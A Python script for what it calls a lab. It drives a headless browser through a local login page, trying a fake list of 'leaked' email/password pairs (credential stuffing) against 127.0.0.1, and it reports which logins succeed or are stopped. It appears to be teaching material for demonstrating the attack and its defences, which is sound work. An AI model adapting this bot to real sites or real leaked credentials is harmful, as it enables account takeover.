"""A credential-stuffing bot for this lab. It can only reach the site on this computer."""

import argparse
import time

from playwright.sync_api import sync_playwright

# A made-up "leak" from another site. One person used the same password here.
LEAKED = (
    ("anna@example.com", "sunshine1"),
    ("ivan@example.com", "qwerty12"),
    ("boris@example.com", "football7"),
    ("maria@example.com", "letmein99"),
    ("diana@example.com", "diana-demo-1"),
    ("emil@example.com", "dragon2020"),
)


def site(port: int) -> str:
    """The only address the bot knows: this computer."""
    if not isinstance(port, int):
        raise ValueError("port must be a number")
    return f"http://127.0.0.1:{port}"


def attack(port: int, pause: float) -> list[tuple[str, int]]:
    """Try every leaked pair once and return the site's answers."""
    answers = []
    with sync_playwright() as p:
        browser = p.chromium.launch()
        page = browser.new_page()
        page.goto(site(port))
        for email, password in LEAKED:
            page.fill("[name=email]", email)
            page.fill("[name=password]", password)
            with page.expect_response("**/login") as response:
                page.click("button")
            answers.append((email, response.value.status))
            time.sleep(pause)
        browser.close()
    return answers


def main() -> None:
    """Attack the running lab site and print what happened."""
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--port", type=int, default=8765)
    parser.add_argument("--pause", type=float, default=1.0, help="seconds between attempts")
    options = parser.parse_args()
    meaning = {200: "LOGGED IN", 401: "wrong password", 403: "stopped"}
    for email, status in attack(options.port, options.pause):
        print(f"{email:22}{meaning.get(status, status)}")


if __name__ == "__main__":
    main()
